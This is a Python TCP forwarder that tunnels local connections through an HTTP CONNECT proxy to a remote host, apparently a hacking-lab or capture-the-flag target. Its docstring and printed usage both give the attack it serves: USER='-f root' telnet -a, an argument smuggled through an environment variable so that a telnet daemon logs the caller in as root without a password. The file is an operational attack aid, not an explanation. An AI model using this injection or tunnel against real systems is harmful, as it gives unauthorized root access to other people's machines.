#!/usr/bin/env python3
"""
TCP forwarder: listens on localhost, forwards via HTTP CONNECT proxy to target.
Usage: python3 forwarder.py <local_port>
Then: USER="-f root" telnet -a localhost <local_port>
"""

import socket, sys, threading, time

PROXY_HOST = "127.0.0.1"
PROXY_PORT = 18080
TARGET_HOST = "node.hackhub.get-shell.com"
TARGET_PORT = 56429

def forward(src, dst, name):
    """Bidirectional data forwarding"""
    try:
        while True:
            data = src.recv(4096)
            if not data:
                break
            dst.sendall(data)
    except:
        pass
    finally:
        for s in [src, dst]:
            try: s.close()
            except: pass

def handle_client(client_sock):
    """Handle a single client connection"""
    # Establish CONNECT tunnel
    proxy_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    proxy_sock.settimeout(30)
    proxy_sock.connect((PROXY_HOST, PROXY_PORT))
    proxy_sock.send(f"CONNECT {TARGET_HOST}:{TARGET_PORT} HTTP/1.1\r\nHost: {TARGET_HOST}:{TARGET_PORT}\r\n\r\n".encode())
    
    resp = b""
    while b"\r\n\r\n" not in resp:
        resp += proxy_sock.recv(4096)
    
    if b"200" not in resp:
        print(f"[!] CONNECT failed: {resp.split(b'\r\n')[0]}")
        client_sock.close()
        return
    
    print("[+] Tunnel established, forwarding...")
    
    # Bidirectional forwarding
    t1 = threading.Thread(target=forward, args=(client_sock, proxy_sock, "C->T"), daemon=True)
    t2 = threading.Thread(target=forward, args=(proxy_sock, client_sock, "T->C"), daemon=True)
    t1.start()
    t2.start()
    t1.join()
    t2.join()

if __name__ == "__main__":
    local_port = int(sys.argv[1]) if len(sys.argv) > 1 else 12345
    
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(("127.0.0.1", local_port))
    server.listen(5)
    print(f"[*] Listening on 127.0.0.1:{local_port}")
    print(f"[*] Forwarding to {TARGET_HOST}:{TARGET_PORT} via proxy")
    print(f"[*] Use: USER='-f root' telnet -a 127.0.0.1 {local_port}")
    
    try:
        while True:
            client, addr = server.accept()
            print(f"[*] Connection from {addr}")
            threading.Thread(target=handle_client, args=(client,), daemon=True).start()
    except KeyboardInterrupt:
        print("\n[*] Shutting down")
        server.close()